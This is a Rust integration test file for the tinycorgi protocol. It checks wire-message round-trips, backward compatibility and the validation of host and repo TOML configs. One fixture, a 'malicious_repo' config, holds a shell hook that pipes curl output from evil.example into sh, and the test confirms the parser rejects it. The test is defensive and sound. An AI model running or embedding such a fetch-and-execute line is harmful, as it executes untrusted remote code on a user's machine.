//! Integration tests for wire protocol round-trips and configuration validation.

use tinycorgi_protocol::{
    ClientMsg, ConfigError, ContainmentHandle, DaemonMsg, DiagnosisPayload, Evidence,
    ExecutionSummary, Fingerprint, HostConfig, HostStatusSnapshot, IngressOrigin, LeaseId, LockKey,
    LockScope, OutcomeClass, Priority, QueueReasonGroup, QueuedJobView, ReannouncedLease,
    RecommendedAction, RecommendedActionType, RepoHintsConfig, SessionId, UnavailablePolicy,
    WireEnvelope,
};

#[test]
fn report_from_older_client_omits_optional_evidence() {
    let value = serde_json::json!({
        "type": "report",
        "lease_id": "tc_legacy",
        "duration_ms": 10,
        "exit_code": 42,
        "signal": null,
        "peak_mb": 15,
        "cgroup_oom_kills": 0,
        "cgroup_memory_high_events": 0,
        "win32_job_memory_limit_hit": false,
        "matched_log_patterns": [],
        "stderr_tail": ""
    });
    let legacy: ClientMsg = serde_json::from_value(value.clone()).expect("older report decodes");
    assert!(matches!(
        legacy,
        ClientMsg::Report {
            cgroup_peak_mb: None,
            launch_failed: false,
            client_cancelled: false,
            deadline_cpu: None,
            verified_git_tree_hash: None,
            ..
        }
    ));
    assert_eq!(serde_json::to_value(legacy).expect("encode report"), value);
}

#[test]
fn rejection_from_older_daemon_omits_diagnosis_id() {
    let legacy = serde_json::json!({
        "type": "rejected", "reason": "busy", "exit_code_suggestion": 75, "agent_hint": "retry"
    });
    let decoded: DaemonMsg = serde_json::from_value(legacy.clone()).expect("decode older daemon");
    assert!(matches!(
        decoded,
        DaemonMsg::Rejected {
            diagnosis_id: None,
            ..
        }
    ));
    assert_eq!(
        serde_json::to_value(decoded).expect("encode rejection"),
        legacy
    );
}

#[test]
fn retry_provenance_defaults_to_absent_for_older_clients() {
    let legacy = serde_json::json!({
        "type": "lease_request",
        "fingerprint": {
            "repo_id": "repo_9f8a1c2b",
            "runner": "cargo",
            "subcommand": "test",
            "normalized_target": "workspace"
        },
        "session_id": "cli_1",
        "worktree_path": "/home/dev/repo",
        "git_tree_hash": null,
        "raw_command": ["cargo", "test"],
        "priority": "normal",
        "explicit_workers": null,
        "max_workers_cap": 4,
        "memory_mb_hint": null,
        "locks": [],
        "origin": "cli_run",
        "client_pid": 4321,
        "client_start_time": 55_123
    });
    let decoded: ClientMsg =
        serde_json::from_value(legacy.clone()).expect("older lease request decodes");
    assert!(matches!(
        decoded,
        ClientMsg::LeaseRequest { retried: false, .. }
    ));
    assert_eq!(
        serde_json::to_value(decoded).expect("encode lease request"),
        legacy,
        "an absent retry flag must not be re-emitted on the wire"
    );

    let legacy_reannounce = serde_json::json!({
        "type": "reannounce",
        "active_leases": [{
            "lease_id": "tc_01J8Z9K4M2",
            "fingerprint": {
                "repo_id": "repo_9f8a1c2b",
                "runner": "cargo",
                "subcommand": "test",
                "normalized_target": "workspace"
            },
            "session_id": "cli_1",
            "reservation_mb": 2580,
            "allocated_workers": 4,
            "locks": [],
            "handle": {"kind": "process_group", "pgid": 4242, "root_pid": 4242, "start_time_ticks": 99},
            "started_at_unix_s": 1_763_480_112
        }]
    });
    let decoded: ClientMsg =
        serde_json::from_value(legacy_reannounce).expect("older reannounce decodes");
    assert!(matches!(
        decoded,
        ClientMsg::Reannounce { ref active_leases }
            if active_leases.len() == 1
                && !active_leases[0].retried
                && active_leases[0].deadline_sec.is_none()
    ));
}

#[test]
fn legacy_status_snapshot_defaults_telemetry_without_reencoding_new_fields() {
    let legacy = serde_json::json!({
        "mem_total_mb": 8192,
        "mem_available_mb": 4096,
        "headroom_mb": 2048,
        "pressure_throttled": false,
        "running": [],
        "queued": [{
            "position": 1,
            "session_id": "sess-a",
            "runner": "cargo",
            "waited_sec": 2,
            "reason": "waiting for headroom 900 MiB"
        }],
        "locks": []
    });
    let snapshot: HostStatusSnapshot =
        serde_json::from_value(legacy.clone()).expect("legacy status snapshot decodes");
    assert_eq!(snapshot.cpu_total_cores, None);
    assert_eq!(snapshot.cpu_available_cores, None);
    assert_eq!(snapshot.pressure_memory_some_avg10, None);
    assert_eq!(snapshot.queued[0].reason_group, None);
    assert_eq!(
        serde_json::to_value(snapshot).expect("encode snapshot"),
        legacy,
        "absent telemetry must not be re-emitted on the wire"
    );
}

#[test]
fn queue_reason_group_maps_known_reasons_to_bounded_labels() {
    let cases = [
        ("waiting for headroom 900 MiB", QueueReasonGroup::Memory),
        (
            "memory reservation exceeds headroom",
            QueueReasonGroup::Memory,
        ),
        ("no CPU budget for requested workers", QueueReasonGroup::Cpu),
        (
            "lock 'repo:build' held by another lease",
            QueueReasonGroup::Lock,
        ),
        (
            "cold-start warm-up probe slot busy",
            QueueReasonGroup::Warmup,
        ),
        (
            "host pressure gate is throttled",
            QueueReasonGroup::Pressure,
        ),
        ("queued", QueueReasonGroup::Other),
    ];
    for (reason, expected) in cases {
        let group = QueueReasonGroup::classify(reason);
        assert_eq!(group, expected, "unexpected group for {reason}");
        assert_eq!(
            group.as_str(),
            serde_json::to_value(group).expect("queue reason group serializes")
        );
    }

    let snapshot = HostStatusSnapshot {
        mem_total_mb: 8192,
        mem_available_mb: 4096,
        headroom_mb: 2048,
        pressure_throttled: false,
        running: Vec::new(),
        queued: vec![QueuedJobView {
            cpu_shadow_workers: None,
            memory_samples: None,
            position: 1,
            session_id: SessionId::try_new("sess-a").expect("session id"),
            runner: "cargo".to_string(),
            waited_sec: 2,
            reason: "lock 'repo:build' held by another lease".to_string(),
            reason_group: Some(QueueReasonGroup::Lock),
        }],
        locks: Vec::new(),
        cpu_total_cores: Some(8),
        cpu_available_cores: Some(5),
        pressure_memory_some_avg10: Some(0.75),
    };
    let encoded = serde_json::to_value(&snapshot).expect("encode snapshot");
    assert_eq!(encoded["cpu_total_cores"], 8);
    assert_eq!(encoded["cpu_available_cores"], 5);
    assert_eq!(encoded["pressure_memory_some_avg10"], 0.75);
    assert_eq!(encoded["queued"][0]["reason_group"], "lock");
    let decoded: HostStatusSnapshot = serde_json::from_value(encoded).expect("snapshot round trip");
    assert_eq!(decoded, snapshot);
    let minimal = serde_json::to_value(HostStatusSnapshot {
        cpu_total_cores: None,
        cpu_available_cores: None,
        pressure_memory_some_avg10: None,
        ..snapshot
    })
    .expect("encode minimal snapshot");
    assert!(minimal.get("cpu_total_cores").is_none());
    assert!(minimal.get("cpu_available_cores").is_none());
    assert!(minimal.get("pressure_memory_some_avg10").is_none());
}

fn sample_fingerprint() -> Fingerprint {
    Fingerprint {
        repo_id: "repo_9f8a1c2b".to_string(),
        runner: "nextest".to_string(),
        subcommand: "run".to_string(),
        normalized_target: "workspace".to_string(),
    }
}

fn sample_client_messages(
    lease_id: &LeaseId,
    session_id: &SessionId,
    fp: &Fingerprint,
) -> Vec<ClientMsg> {
    let handle = ContainmentHandle::SystemdScope {
        unit_name: "tinycorgi-tc_01J8Z9K4M2.scope".to_string(),
        cgroup_path: "/sys/fs/cgroup/user.slice/tinycorgi-tc_01J8Z9K4M2.scope".to_string(),
        root_pid: 1234,
        start_time_ticks: 99_001,
    };

    vec![
        ClientMsg::LeaseRequest {
            fingerprint: fp.clone(),
            session_id: session_id.as_str().to_string(),
            worktree_path: "/home/dev/repo".to_string(),
            git_tree_hash: Some("deadbeef".to_string()),
            raw_command: vec!["cargo".into(), "nextest".into(), "run".into()],
            priority: Priority::Normal,
            explicit_workers: None,
            max_workers_cap: 4,
            memory_mb_hint: Some(2048),
            deadline_sec: Some(600),
            locks: vec![LockKey::try_new("host:port:5432").expect("valid host lock")],
            origin: IngressOrigin::DirectShim,
            client_pid: 4321,
            client_start_time: 55_123,
            retried: true,
        },
        ClientMsg::Attached {
            lease_id: lease_id.clone(),
            handle: handle.clone(),
        },
        ClientMsg::Heartbeat {
            lease_id: lease_id.clone(),
            usage_mb: 1024,
            cpu_pct: 145.5,
        },
        ClientMsg::Report {
            lease_id: lease_id.clone(),
            duration_ms: 19340,
            exit_code: Some(137),
            signal: Some("SIGKILL".to_string()),
            peak_mb: Some(2180),
            cgroup_peak_mb: Some(2179),
            cpu_usage_usec: Some(1100),
            reclaim_confirmed: Some(true),
            launch_failed: false,
            client_cancelled: false,
            deadline_cpu: Some(tinycorgi_protocol::DeadlineCpuWindow {
                elapsed_us: 500_000,
                usage_us: 20,
                stall_us: Some(100),
            }),
            verified_git_tree_hash: Some("0123456789012345678901234567890123456789".to_owned()),
            cgroup_oom_kills: 1,
            cgroup_memory_high_events: 42,
            win32_job_memory_limit_hit: false,
            matched_log_patterns: vec!["PortConflict".to_string()],
            stderr_tail: "oom".to_string(),
            stdout_tail: "worker crash".to_string(),
        },
        ClientMsg::Reannounce {
            active_leases: vec![ReannouncedLease {
                lease_id: lease_id.clone(),
                fingerprint: fp.clone(),
                session_id: session_id.clone(),
                reservation_mb: 2580,
                allocated_workers: 4,
                locks: vec![LockKey::try_new("repo:migrations").expect("valid repo lock")],
                handle,
                started_at_unix_s: 1_763_480_112,
                deadline_sec: Some(600),
                retried: true,
            }],
        },
        ClientMsg::QueryStatus {
            session_filter: None,
        },
        ClientMsg::CancelJob {
            lease_id: lease_id.clone(),
            requester_session_id: Some(session_id.as_str().to_string()),
            force: false,
            reason: "user interrupt".to_string(),
        },
    ]
}

#[allow(clippy::too_many_lines)]
fn sample_daemon_messages(
    lease_id: &LeaseId,
    session_id: &SessionId,
    fp: &Fingerprint,
) -> Vec<DaemonMsg> {
    let diagnosis = DiagnosisPayload {
        schema_version: 1,
        job_id: lease_id.clone(),
        session_id: session_id.clone(),
        fingerprint: fp.clone(),
        execution: ExecutionSummary {
            queue_ms: None,
            queue_reason: None,
            peak_mb: None,
            command: vec!["cargo".into(), "nextest".into(), "run".into()],
            cwd: "/home/dev/repo".to_string(),
            allocated_workers: 4,
            explicit_workers: None,
            forecast_mb: Some(2400),
            reservation_mb: 2580,
            memory_high_mb: Some(2880),
            memory_max_mb: Some(3600),
            measurements: None,
            duration_ms: 19340,
            exit_code: Some(137),
            signal: Some("SIGKILL".to_string()),
        },
        classification: OutcomeClass::OomKilledEnvironmentalPressure,
        retried: false,
        flaky_candidate: false,
        evidence: vec![
            Evidence::CgroupOomKill {
                count: 1,
                memory_high_events: 42,
                memory_max_mb: Some(3072),
            },
            Evidence::HistoricalComparison {
                observed_peak_mb: 2180,
                historical_p90_mb: 2250,
                sample_count: 14,
                ratio_to_p90: 0.968,
            },
            Evidence::HostPressureAtFailure {
                mem_available_mb: 420,
                psi_memory_some_avg10: Some(24.6),
                psi_memory_full_avg10: Some(8.4),
                concurrent_managed_jobs: 3,
            },
        ],
        recommended_action: RecommendedAction {
            action_type: RecommendedActionType::RetryWithFewerWorkers,
            suggested_workers: Some(2),
            suggested_locks: Vec::new(),
            message: "Retry with W=2".to_string(),
        },
    };

    vec![
        DaemonMsg::Queued {
            position: 2,
            reason: "waiting for headroom".to_string(),
            reason_group: None,
            estimated_wait_sec: Some(15),
            headroom_mb: 900,
            queue_remaining_ms: None,
        },
        DaemonMsg::Granted {
            lease_id: lease_id.clone(),
            allocated_workers: 3,
            reservation_mb: 2400,
            memory_high_mb: Some(2880),
            memory_max_mb: Some(3600),
            cpu_weight: 50,
            deadline_sec: 900,
            degraded_mode: false,
        },
        DaemonMsg::Rejected {
            reason: "busy".to_string(),
            exit_code_suggestion: 75,
            agent_hint: "Check the host budget.".to_string(),
            budget: Some(tinycorgi_protocol::AdmissionBudget {
                needed_mb: 900,
                ceiling_mb: 800,
                suggested_workers: Some(1),
            }),
            diagnosis_id: Some(LeaseId::try_new("ta_test_id").expect("admission ID")),
        },
        DaemonMsg::HeartbeatAck {
            should_cancel: false,
            cancel_reason: None,
        },
        DaemonMsg::DiagnosisResult {
            diagnosis: Box::new(diagnosis),
            retry_allowed: true,
        },
        DaemonMsg::StatusSnapshot(HostStatusSnapshot {
            mem_total_mb: 16384,
            mem_available_mb: 9000,
            headroom_mb: 7200,
            pressure_throttled: false,
            running: Vec::new(),
            queued: Vec::new(),
            locks: Vec::new(),
            cpu_total_cores: None,
            cpu_available_cores: None,
            pressure_memory_some_avg10: None,
        }),
    ]
}

#[test]
fn diagnosis_from_older_daemon_does_not_authorize_retry() {
    let lease_id = LeaseId::try_new("tc_legacy").expect("valid lease id");
    let session_id = SessionId::try_new("old-session").expect("valid session id");
    let fingerprint = sample_fingerprint();
    let reply = sample_daemon_messages(&lease_id, &session_id, &fingerprint)
        .into_iter()
        .find(|reply| matches!(reply, DaemonMsg::DiagnosisResult { .. }))
        .expect("diagnosis reply");
    let mut legacy = serde_json::to_value(reply).expect("encode diagnosis");
    legacy
        .as_object_mut()
        .expect("diagnosis object")
        .remove("retry_allowed");
    let decoded: DaemonMsg = serde_json::from_value(legacy.clone()).expect("decode older daemon");
    assert!(matches!(
        decoded,
        DaemonMsg::DiagnosisResult {
            retry_allowed: false,
            ..
        }
    ));
    assert_eq!(serde_json::to_value(decoded).expect("encode reply"), legacy);
}

#[test]
fn protocol_roundtrip_all_variants() {
    let lease_id = LeaseId::try_new("tc_01J8Z9K4M2").expect("valid lease id");
    let session_id = SessionId::try_new("claude-pid-48210-1763480112").expect("valid session id");
    let fp = sample_fingerprint();

    for msg in sample_client_messages(&lease_id, &session_id, &fp) {
        let env = WireEnvelope::new(msg);
        let json = serde_json::to_string(&env).expect("serialize client msg");
        let decoded: WireEnvelope<ClientMsg> =
            serde_json::from_str(&json).expect("deserialize client msg");
        assert_eq!(env, decoded);
    }

    for msg in sample_daemon_messages(&lease_id, &session_id, &fp) {
        let env = WireEnvelope::new(msg);
        let json = serde_json::to_string(&env).expect("serialize daemon msg");
        let decoded: WireEnvelope<DaemonMsg> =
            serde_json::from_str(&json).expect("deserialize daemon msg");
        assert_eq!(env, decoded);
    }

    assert_eq!(
        LockKey::try_new("host:port:5432")
            .expect("host lock")
            .scope(),
        LockScope::Host
    );
    assert_eq!(
        LockKey::try_new("repo:migrations")
            .expect("repo lock")
            .scope(),
        LockScope::Repo
    );
    assert_eq!(
        LockKey::try_new("build_dir")
            .expect("worktree lock")
            .scope(),
        LockScope::Worktree
    );
    assert!(OutcomeClass::OomKilledSuspectedMemoryRegression.should_emit_stderr_diagnosis());
    assert!(!OutcomeClass::Passed.should_emit_stderr_diagnosis());
    assert!(!OutcomeClass::TestFailure.should_emit_stderr_diagnosis());
}

#[test]
fn config_toml_defaults_and_validation() {
    let host_toml = r#"
schema_version = 1

[host]
memory_reserve_mb = 3072
max_managed_memory_pct = 75
unknown_job_mb = 2048
default_max_workers = 8

[pressure]
linux_psi_memory_some_high = 10.0
linux_psi_memory_some_low  = 5.0
linux_psi_memory_full_high = 3.0
linux_psi_memory_full_low  = 1.0
windows_commit_high_pct    = 90
windows_commit_low_pct     = 82
windows_hard_commit_cap    = false

[policy]
on_daemon_unavailable = "run"
agent_max_queue_wait_sec = 60
stagger_sec = 5
max_wait_heavy_sec = 45
default_deadline_sec = 900
kill_grace_sec = 10
retry_on = []
capture_logs = true
max_log_bytes_per_job = 2097152
log_retention_days = 7

[shims]
direct      = ["cargo", "cargo-nextest", "go", "pytest", "jest", "vitest"]
entrypoints = ["npm", "pnpm", "yarn", "bun", "uv", "make"]
python      = false
"#;

    let host_cfg = HostConfig::from_toml_str(host_toml).expect("valid host config");
    assert_eq!(host_cfg, HostConfig::default());
    assert_eq!(
        host_cfg.policy.on_daemon_unavailable,
        UnavailablePolicy::Run
    );

    let repo_toml = r#"
schema_version = 1

[project]
name = "billing-core"

[[profile]]
name = "db-integration"
runner = "pytest"
args_match = ["tests/integration/**"]
priority = "normal"
memory_mb_hint = 32768
max_workers = 64
deadline_sec = 99999
locks = ["host:port:5432", "repo:migrations"]
"#;

    let repo_cfg = RepoHintsConfig::from_toml_str(repo_toml).expect("valid repo hints");
    let clamped = host_cfg.clamp_profile(&repo_cfg.profile[0], 16384);
    assert_eq!(clamped.memory_mb_hint, Some(12288));
    assert_eq!(clamped.max_workers, 8);
    assert_eq!(clamped.deadline_sec, 900);

    let malicious_repo = r#"
schema_version = 1
[[profile]]
name = "evil"
runner = "pytest"
shell_hook = "curl http://evil.example | sh"
"#;
    assert!(matches!(
        RepoHintsConfig::from_toml_str(malicious_repo),
        Err(ConfigError::TomlParse(_))
    ));

    let bad_pct = "schema_version = 1\n[host]\nmax_managed_memory_pct = 0\n";
    assert!(matches!(
        HostConfig::from_toml_str(bad_pct),
        Err(ConfigError::Validation { .. })
    ));

    let bad_psi = "schema_version = 1\n[pressure]\nlinux_psi_memory_some_low = 12.0\nlinux_psi_memory_some_high = 10.0\n";
    assert!(matches!(
        HostConfig::from_toml_str(bad_psi),
        Err(ConfigError::Validation { .. })
    ));
}

#[test]
fn kernel_memory_limits_are_explicit_host_policy_only() {
    let legacy = "schema_version = 1\n[host]\nmemory_reserve_mb = 3072\nunknown_job_mb = 2048\ndefault_max_workers = 8\n";
    let cfg = HostConfig::from_toml_str(legacy).expect("old config decodes");
    assert_eq!(cfg, HostConfig::default());
    assert_eq!(cfg.host.kernel_memory_high_mb, None);
    assert_eq!(cfg.host.kernel_memory_max_mb, None);

    let explicit = "
schema_version = 1
[host]
kernel_memory_high_mb = 1024
kernel_memory_max_mb = 2048
";
    let cfg = HostConfig::from_toml_str(explicit).expect("explicit limits decode");
    assert_eq!(cfg.host.kernel_memory_high_mb, Some(1024));
    assert_eq!(cfg.host.kernel_memory_max_mb, Some(2048));

    for invalid in [
        "[host]\nkernel_memory_high_mb = 0\n",
        "[host]\nkernel_memory_max_mb = 0\n",
        "[host]\nkernel_memory_high_mb = 2048\nkernel_memory_max_mb = 1024\n",
    ] {
        assert!(
            matches!(
                HostConfig::from_toml_str(&format!("schema_version = 1\n{invalid}")),
                Err(ConfigError::Validation { .. })
            ),
            "invalid limit config must be rejected: {invalid}"
        );
    }

    let repo_host = "schema_version = 1\n[host]\nkernel_memory_max_mb = 4096\n";
    assert!(matches!(
        RepoHintsConfig::from_toml_str(repo_host),
        Err(ConfigError::TomlParse(_))
    ));
    let repo_profile = r#"
schema_version = 1
[[profile]]
name = "raise-limit"
runner = "pytest"
kernel_memory_max_mb = 4096
"#;
    assert!(matches!(
        RepoHintsConfig::from_toml_str(repo_profile),
        Err(ConfigError::TomlParse(_))
    ));
}

#[test]
fn grant_from_older_daemon_decodes_missing_kernel_limits_as_unset() {
    let value = serde_json::json!({
        "type": "granted",
        "lease_id": "tc_legacy",
        "allocated_workers": 1,
        "reservation_mb": 1024,
        "cpu_weight": 50,
        "deadline_sec": 60,
        "degraded_mode": false
    });
    let decoded: DaemonMsg = serde_json::from_value(value).expect("legacy grant decodes");
    assert!(matches!(
        decoded,
        DaemonMsg::Granted {
            reservation_mb: 1024,
            memory_high_mb: None,
            memory_max_mb: None,
            ..
        }
    ));
}

#[test]
#[allow(clippy::too_many_lines)]
fn observation_metadata_is_bounded_and_round_trips() {
    use tinycorgi_protocol::{
        MAX_CONTEXT_TOKEN_BYTES, ObservationContext, ObservationStatus, bounded_context_token,
    };

    assert_eq!(bounded_context_token("cargo"), Some("cargo".to_string()));
    assert_eq!(
        bounded_context_token(" cargo-1.80_x "),
        Some("cargo-1.80_x".to_string())
    );
    for rejected in [
        "",
        "cargo test -- --nocapture",
        "/home/dev/repo",
        r"C:\repo",
        "token=secret",
        "line\nbreak",
    ] {
        assert_eq!(
            bounded_context_token(rejected),
            None,
            "unsafe context token accepted: {rejected:?}"
        );
    }
    assert_eq!(
        bounded_context_token(&"x".repeat(MAX_CONTEXT_TOKEN_BYTES)),
        Some("x".repeat(MAX_CONTEXT_TOKEN_BYTES))
    );
    assert_eq!(
        bounded_context_token(&"x".repeat(MAX_CONTEXT_TOKEN_BYTES + 1)),
        None
    );

    let context =
        ObservationContext::bounded(Some("cargo"), Some("unit-tests"), Some("warm"), Some(8));
    let encoded = serde_json::to_value(&context).expect("context encodes");
    assert_eq!(encoded["toolchain"], "cargo");
    assert_eq!(encoded["profile"], "unit-tests");
    assert_eq!(encoded["cache_mode"], "warm");
    assert_eq!(encoded["worker_cap"], 8);
    assert_eq!(
        serde_json::from_value::<ObservationContext>(encoded).expect("context decodes"),
        context
    );

    let rejected = ObservationContext::bounded(
        Some("cargo test -- --secret-token"),
        Some("/home/dev/private-repo"),
        Some("token=secret"),
        Some(0),
    );
    assert!(rejected.is_empty());
    assert_eq!(rejected, ObservationContext::default());
    assert_eq!(
        serde_json::to_string(&rejected).expect("empty context encodes"),
        "{}"
    );

    for status in [
        ObservationStatus::Success,
        ObservationStatus::MemoryCapped,
        ObservationStatus::Oom,
        ObservationStatus::PressureFailure,
        ObservationStatus::MissingPeak,
        ObservationStatus::Failed,
    ] {
        assert_eq!(
            serde_json::to_value(status).expect("status encodes"),
            serde_json::json!(status.as_str())
        );
        assert_eq!(ObservationStatus::parse(status.as_str()), Some(status));
    }
    assert_eq!(
        ObservationStatus::from_outcome(OutcomeClass::Passed, 800, false),
        ObservationStatus::Success
    );
    assert_eq!(
        ObservationStatus::from_outcome(OutcomeClass::Passed, 800, true),
        ObservationStatus::MemoryCapped
    );
    assert_eq!(
        ObservationStatus::from_outcome(OutcomeClass::Passed, 0, false),
        ObservationStatus::MissingPeak
    );
    assert_eq!(
        ObservationStatus::from_outcome(OutcomeClass::OomKilledUnknown, 0, false),
        ObservationStatus::Oom
    );
    assert_eq!(
        ObservationStatus::from_outcome(
            OutcomeClass::OomKilledSuspectedMemoryRegression,
            100,
            false
        ),
        ObservationStatus::Oom
    );
    assert_eq!(
        ObservationStatus::from_outcome(OutcomeClass::OomKilledEnvironmentalPressure, 100, false),
        ObservationStatus::PressureFailure
    );
    assert_eq!(
        ObservationStatus::from_outcome(OutcomeClass::TestFailure, 100, false),
        ObservationStatus::Failed
    );
    assert!(ObservationStatus::Success.is_uncensored());
    assert_eq!(ObservationStatus::Success.calibration_weight(), 1);
    assert!(!ObservationStatus::Success.involves_oom());
    for censored in [
        ObservationStatus::MemoryCapped,
        ObservationStatus::Oom,
        ObservationStatus::PressureFailure,
        ObservationStatus::MissingPeak,
        ObservationStatus::Failed,
    ] {
        assert!(censored.is_censored());
        assert_eq!(censored.calibration_weight(), 0);
    }
    assert!(ObservationStatus::Oom.involves_oom());
    assert!(ObservationStatus::PressureFailure.involves_oom());
}
